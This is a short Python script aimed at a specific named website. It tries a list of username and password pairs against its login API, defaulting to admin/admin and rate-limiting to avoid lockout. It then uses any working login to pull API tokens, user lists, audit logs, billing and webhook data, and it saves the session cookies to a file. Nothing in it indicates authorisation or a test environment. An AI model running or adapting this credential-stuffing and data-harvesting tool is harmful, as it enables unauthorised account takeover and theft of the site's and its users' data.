import os, json, time, urllib.request, urllib.error, http.cookiejar

BASE='https://g.hotkey.top'
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36'
cj=http.cookiejar.CookieJar()
op=urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))

def call(path, data=None, method=None, extra=None):
    h={'Origin':BASE,'Referer':BASE+'/','User-Agent':UA,'Content-Type':'application/json'}
    if extra: h.update(extra)
    body=None
    if data is not None:
        body=json.dumps(data).encode(); method=method or 'POST'
    req=urllib.request.Request(BASE+path, data=body, headers=h, method=method or 'GET')
    try:
        r=op.open(req, timeout=45)
        return r.status, dict(r.headers), r.read().decode('utf-8','replace')
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read().decode('utf-8','replace')
    except Exception as e:
        return -1, {}, 'ERR '+repr(e)

try:
    creds=json.loads(os.environ.get('CREDS') or '[]')
except Exception:
    creds=[]
if not creds: creds=[["admin","admin",""]]
delay=float(os.environ.get('DELAY') or '6')

print('creds count', len(creds), 'delay', delay, flush=True)
ok=[]
for item in creds:
    u,p,t = (list(item)+['',''])[:3]
    st,hd,body=call('/api/login',{'username':u,'password':p,'turnstile_token':t})
    print('%s|%s|tok=%s -> %s | ra=%s | %s'%(u,p,t,st,hd.get('Retry-After',''),body[:500]), flush=True)
    if st==200: ok.append([u,p,t])
    time.sleep(delay)

print('OK_CREDS', ok, flush=True)
if ok:
    for path in ['/api/me','/api/session','/api/announcement/latest','/api/api-tokens','/api/accounts','/api/billing-accounts','/api/projects','/api/users','/api/audit-logs','/api/settlements','/api/domains','/api/proxies','/api/managers','/api/principals','/api/suppliers','/api/webhook-settings','/api/webhook-settings/logs']:
        st,hd,body=call(path)
        print('== GET',path,st,len(body), flush=True)
        print(body[:8000], flush=True)
        time.sleep(0.8)
    open('cookies.txt','w').write(str(list(cj)))
